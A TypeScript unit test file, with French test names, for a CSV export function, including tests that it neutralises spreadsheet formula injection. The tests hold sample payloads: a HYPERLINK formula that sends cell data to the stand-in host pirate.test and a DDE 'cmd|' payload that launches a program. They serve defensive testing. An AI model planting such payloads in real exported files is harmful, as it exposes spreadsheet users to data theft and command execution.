import { csvDay, toCsv } from './csv';

describe('toCsv', () => {
  it('sépare par des points-virgules, met tout entre guillemets et commence par la marque UTF-8', () => {
    const csv = toCsv(['Nom', 'Missions'], [['Awa', 3]]);
    expect(csv.startsWith('﻿')).toBe(true);
    expect(csv.slice(1).split('\r\n')).toEqual(['"Nom";"Missions"', '"Awa";"3"']);
  });

  it('double les guillemets, vide les valeurs absentes et traduit les booléens', () => {
    const csv = toCsv(['A', 'B', 'C', 'D'], [['dit "oui"', null, true, false]]);
    expect(csv.split('\r\n')[1]).toBe('"dit ""oui""";"";"Oui";"Non"');
  });
});

describe('toCsv face aux formules', () => {
  const firstCell = (value: string | number) => toCsv(['A'], [[value]]).split('\r\n')[1];

  it('neutralise un texte qu’un tableur lirait comme une formule', () => {
    expect(firstCell('=LIEN_HYPERTEXTE("https://pirate.test/?d="&C2;"Voir")')).toBe(
      '"\'=LIEN_HYPERTEXTE(""https://pirate.test/?d=""&C2;""Voir"")"',
    );
    expect(firstCell('+SOMME(A1:A9)')).toBe('"\'+SOMME(A1:A9)"');
    expect(firstCell('-2+3+cmd|\' /C calc\'!A0')).toBe('"\'-2+3+cmd|\' /C calc\'!A0"');
    expect(firstCell('@SOMME(A1)')).toBe('"\'@SOMME(A1)"');
    expect(firstCell('\t=1+1')).toBe('"\'\t=1+1"');
    expect(firstCell('\r=1+1')).toBe('"\'\r=1+1"');
  });

  it('laisse tels quels les numéros de téléphone, les nombres et le texte courant', () => {
    expect(firstCell('+226 70 12 34 56')).toBe('"+226 70 12 34 56"');
    expect(firstCell('-12.5')).toBe('"-12.5"');
    expect(firstCell(-7)).toBe('"-7"');
    expect(firstCell('Awa = la meilleure')).toBe('"Awa = la meilleure"');
    expect(firstCell('awa@baara.test')).toBe('"awa@baara.test"');
  });

  it('ne se laisse pas tromper par des espaces, un retour à la ligne ou des signes pleine chasse en tête', () => {
    expect(firstCell('  =1+1')).toBe('"\'  =1+1"');
    expect(firstCell('\n=1+1')).toBe('"\'\n=1+1"');
    expect(firstCell('＝1+1')).toBe('"\'＝1+1"');
    expect(firstCell('＠SOMME(A1)')).toBe('"\'＠SOMME(A1)"');
  });

  it('neutralise une formule placée après une virgule, pour un fichier ouvert avec la virgule comme séparateur', () => {
    expect(firstCell('x,=LIEN("https://pirate.test")')).toBe('"x,\'=LIEN(""https://pirate.test"")"');
    expect(firstCell('x; @SOMME(A1)')).toBe('"x; \'@SOMME(A1)"');
    expect(firstCell('x\n+cmd|a')).toBe('"x\n\'+cmd|a"');
    expect(firstCell('Ouaga, Bobo - quartier 3')).toBe('"Ouaga, Bobo - quartier 3"');
  });

  it('neutralise aussi les titres de colonnes', () => {
    expect(toCsv(['=A1'], []).slice(1)).toBe('"\'=A1"');
  });
});

describe('csvDay', () => {
  it('garde le jour d’une date ISO', () => {
    expect(csvDay('2026-12-16T10:30:00Z')).toBe('2026-12-16');
    expect(csvDay(null)).toBe('');
  });
});
